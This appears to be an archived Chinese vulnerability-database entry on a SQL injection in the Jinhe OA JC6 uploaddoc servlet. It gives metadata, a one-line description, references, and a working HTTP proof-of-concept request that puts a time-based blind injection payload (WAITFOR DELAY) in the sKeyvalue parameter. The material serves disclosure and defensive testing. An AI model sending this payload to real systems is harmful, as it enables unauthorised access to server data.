---
title: 金和OA JC6 uploaddoc SQL注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: 金和
product: 金和OA
published: '2024-02-21'
poc: Public
language: http
source: https://stack.chaitin.com/vuldb/detail/6af3bc50-0097-446b-baa2-65a390549b7f
biupoc_url: https://poc.biu.life/ti/3-BjsewJudRTssaXtv3B79drKhYb5A2R0nOWGX3XNQXgeJaqDEXHNQR-rqTMkv3d6LNERnAK7uBQox1ABH25
references:
- https://cn-sec.com/archives/2870107.html
- https://www.ddpoc.com/poc/DVB-2021-2815.html
- https://blog.csdn.net/qq_44905116/article/details/135554202
- https://security.zone.ci/e/tags/?tagname=%E9%87%91%E5%92%8Coa
- https://hardware.clicksun.cn/mis/bbs/showapp.asp?id=33001
- https://cn-sec.com/archives/4608562.html
- https://update.nsfocusglobal.com/update/listNewipsDetail/v/rule5.6.11_v2
---

# 金和OA JC6 uploaddoc SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/3-BjsewJudRTssaXtv3B79drKhYb5A2R0nOWGX3XNQXgeJaqDEXHNQR-rqTMkv3d6LNERnAK7uBQox1ABH25) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：金和OA
- **收录日期**：2024-02-21
- **PoC 状态**：Public

## 描述

金和OA JC6 uploaddoc SQL注入漏洞,攻击者可利用此漏洞获取服务器敏感信息

## PoC

```http
POST /jc6/servlet/uploaddoc HTTP/1.1
Host: 
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3
Accept-Encoding: gzip
Connection: keep-alive
Content-Length: 50
Content-Type: application/x-www-form-urlencoded
User-Agent: Mozilla/5.0 (Windows NT 6.1; WOW64; rv:54.0) Gecko/20100101 Firefox/54.0

key=readimage&sKeyvalue=1';WAITFOR DELAY '0:0:3'--
```

独立文件：[`pocs/2024/2024_金和oa-jc6-uploaddoc-sql注入漏洞.http`](../../pocs/2024/2024_金和oa-jc6-uploaddoc-sql注入漏洞.http)


## 参考链接

- 来源：https://stack.chaitin.com/vuldb/detail/6af3bc50-0097-446b-baa2-65a390549b7f
- https://cn-sec.com/archives/2870107.html
- https://www.ddpoc.com/poc/DVB-2021-2815.html
- https://blog.csdn.net/qq_44905116/article/details/135554202
- https://security.zone.ci/e/tags/?tagname=%E9%87%91%E5%92%8Coa
- https://hardware.clicksun.cn/mis/bbs/showapp.asp?id=33001
- https://cn-sec.com/archives/4608562.html
- https://update.nsfocusglobal.com/update/listNewipsDetail/v/rule5.6.11_v2
